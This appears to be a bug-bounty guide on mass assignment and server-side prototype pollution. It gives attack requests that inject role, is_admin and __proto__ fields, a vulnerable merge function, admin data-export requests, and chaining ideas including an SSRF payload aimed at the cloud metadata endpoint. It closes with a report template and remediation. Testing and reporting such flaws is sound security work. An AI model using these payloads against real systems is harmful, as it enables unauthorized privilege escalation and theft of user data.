# 43 - Authorization - Mass Assignment Privilege Escalation

## Summary

This guide covers mass assignment (also called autobinding) and server-side prototype pollution. You escalate privileges by injecting unexpected properties into request bodies -- `role: admin`, `is_admin: true`, `permissions: ["*"]`, or `__proto__` keys -- that the server unsafely binds directly to internal objects.

## Attacker Mindset

"What happens if I just include extra parameters in this JSON?"

You think like a developer who forgot to whitelist fields. HTTP requests carry data, and frameworks often map that data directly to database records or objects. The developer expects `{email, password}` but you send `{email, password, role, is_admin, permissions}`.

You think in three directions:

1. **Direct privilege escalation**: The User model has a `role` or `is_admin` field. The update endpoint maps your JSON body directly to the model. You set `role: "admin"` or `is_admin: true` and the server writes it to the database.
2. **Nested attribute assignment**: Rails-style `accepts_nested_attributes_for` or Django's inline form sets. You send `user[role]=admin` or `profile[attributes][role]=admin`.
3. **Prototype pollution on Node.js**: You inject `"__proto__": {"isAdmin": true}` into a JSON body. The server merges your payload into a JavaScript object without sanitizing `__proto__` keys. Every object in the application inherits `isAdmin: true`.

## Impact Amplification Strategy

You demonstrate maximum business impact by targeting:

- Registration endpoints: create an admin account from the start.
- Profile update endpoints: promote your existing user to admin.
- Team/organization endpoints: grant yourself `owner` or `billing_admin` role to access payment data.
- API key creation endpoints: inject `permissions: ["read", "write", "delete"]` to create a key with full access.

You amplify by showing data access only available to admins: "After sending `role: admin` in the profile update request, I viewed all 842,000 customer payment records at `GET /api/v2/admin/payments/export`."

## Attack Chain

### Step 1: Map the user model

You create a test account and inspect what fields come back:

```http
GET /api/v2/user/profile HTTP/1.1
Authorization: Bearer <your_token>
```

Response:
```json
{
  "id": 123,
  "email": "test@test.com",
  "name": "Test User",
  "role": "user",
  "is_admin": false,
  "permissions": ["read"],
  "plan": "free",
  "created_at": "2024-01-01T00:00:00Z"
}
```

You note every field. `role`, `is_admin`, and `permissions` are your targets.

### Step 2: Mass assignment on profile update

You find a PATCH or PUT endpoint:

```http
PATCH /api/v2/user/profile HTTP/1.1
Host: target.com
Authorization: Bearer <your_token>
Content-Type: application/json

{
  "name": "Hacker",
  "role": "admin",
  "is_admin": true,
  "permissions": ["read", "write", "delete", "admin"]
}
```

You check the response:
```json
{
  "id": 123,
  "email": "test@test.com",
  "name": "Hacker",
  "role": "admin",
  "is_admin": true,
  "permissions": ["read", "write", "delete", "admin"]
}
```

If `role` changed to `admin`, you have escalated privilege.

### Step 3: Mass assignment on registration

When profile update fails, you try the registration endpoint:

```http
POST /api/v2/auth/register HTTP/1.1
Host: target.com
Content-Type: application/json

{
  "email": "attacker@evil.com",
  "password": "Password1!",
  "role": "admin",
  "is_admin": true
}
```

The server creates your account with admin privileges from the start.

### Step 4: Nested attribute bypass

When direct fields do not work, you try nested formats:

```http
PATCH /api/v2/user/profile HTTP/1.1
Content-Type: application/json

{
  "user": {
    "name": "Hacker",
    "role": "admin"
  }
}
```

Or:
```http
PATCH /api/v2/user/profile HTTP/1.1
Content-Type: application/x-www-form-urlencoded

user[name]=Hacker&user[role]=admin
```

Or:
```http
PATCH /api/v2/user/profile HTTP/1.1
Content-Type: application/json

{
  "name": "Hacker",
  "user_attributes": {
    "role": "admin"
  }
}
```

### Step 5: Node.js prototype pollution

When the server runs on Node.js and uses unsafe object merge:

```http
PATCH /api/v2/user/profile HTTP/1.1
Host: target.com
Authorization: Bearer <your_token>
Content-Type: application/json

{
  "name": "Hacker",
  "__proto__": {
    "isAdmin": true,
    "role": "admin"
  }
}
```

The merge function copies properties into a new object without filtering `__proto__`:

```javascript
// Vulnerable pattern
function merge(a, b) {
  for (let key in b) {
    a[key] = b[key];
  }
  return a;
}
```

After this merge, every object in the application's runtime inherits `isAdmin: true`. You access any admin endpoint.

### Step 6: Validate escalation

You access a restricted endpoint:

```http
GET /api/v2/admin/users?limit=10 HTTP/1.1
Authorization: Bearer <your_token>
```

If the server returns user data including PII for other users, you have confirmed privilege escalation.

### Step 7: Extract sensitive data

You iterate through endpoints that expose financial or personal data:

```http
GET /api/v2/admin/payments?limit=1000 HTTP/1.1
GET /api/v2/admin/users/export HTTP/1.1
GET /api/v2/admin/audit-logs HTTP/1.1
```

## CVSS Vector & Score

**CVSS v3.1: 8.8 High (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H)**

- **AV:N** (Network): Attacker sends requests remotely.
- **AC:L** (Low): No special conditions. You just add a JSON field.
- **PR:L** (Low): Attack requires a valid user account (registration is typically public).
- **UI:N** (None): No victim interaction required.
- **S:U** (Unchanged): Compromise stays within the application.
- **C:H** (High): Full data confidentiality loss -- administrator-level data access.
- **I:H** (High): Attacker modifies data at admin level.
- **A:H** (High): Attacker can delete users, databases, or disable the application.

**Note**: When the registration endpoint accepts mass assignment with no authentication required (PR:N), the score increases to **9.8 Critical**.

## Chaining Opportunities

- **Mass Assignment + IDOR = Any User Escalation**: After escalating to admin, use IDOR to access or modify any user's account: `PATCH /api/v2/users/{victim_id}/profile` with `role: user` to downgrade them.
- **Mass Assignment + SSRF = Internal Pivot**: Set a `webhook_url` or `callback_url` field to an internal IP: `"webhook_url": "http://169.254.169.254/latest/meta-data/"`. The server sends internal data to a URL you control.
- **Prototype Pollution + RCE = Full Server Compromise**: Chain prototype pollution with a known gadget (e.g., `child_process.exec` in a template engine or a popular npm package) to execute system commands. Set `__proto__.shell` to `/proc/self/environ` or use a tool like `pp-finder` to locate exploitable gadgets.
- **Mass Assignment + File Upload = Stored XSS**: Create an admin via mass assignment, then upload a malicious file (e.g., SVG with XSS payload) that admin-only users can access.

Chaining impact: **CVSS 10.0 Critical** -- remote code execution on the server.

## Report Template

**Summary**: The profile update endpoint `PATCH /api/v2/user/profile` binds the entire JSON request body to the User model without a whitelist. An authenticated user escalates to admin by including `role: admin` in the request.

**Steps to Reproduce**:

1. You registered a test account at `POST /api/v2/auth/register` with email `test@test.com` and password `Test123!`.
2. You sent a PATCH request to `https://target.com/api/v2/user/profile`:
   ```http
   PATCH /api/v2/user/profile HTTP/1.1
   Authorization: Bearer <token>
   Content-Type: application/json

   {"name": "Hacker", "role": "admin"}
   ```
3. The server responded with `"role": "admin"`.
4. You accessed `GET /api/v2/admin/users` and received all user records, including email addresses, phone numbers, and hashed passwords (screenshot attached).

**Impact**: Any authenticated user escalates to administrator. This exposes all user PII, payment records, and internal application data. An attacker deletes users, modifies transactions, or exfiltrates the entire database.

**Remediation**: Implement a strict allowlist of bindable fields using a parameter sanitization library or framework feature. Never use `request.body` or `params` directly in model operations. Use Data Transfer Objects (DTOs) or input schemas that explicitly define accepted fields. For Node.js, sanitize `__proto__`, `constructor`, and `prototype` keys in all object merge operations.

## Business Risk

**$500,000-$3M fraud and data breach potential**. A single extra field in a JSON body grants administrative access to the entire platform. An attacker exports all customer PII (GDPR fine: up to 4% of annual revenue), modifies pricing or balances, deletes production data, or plants backdoors. In fintech and healthcare apps, regulatory penalties include PCI-DSS Level 1 fines ($100K/month) and HIPAA violations ($50K per record).
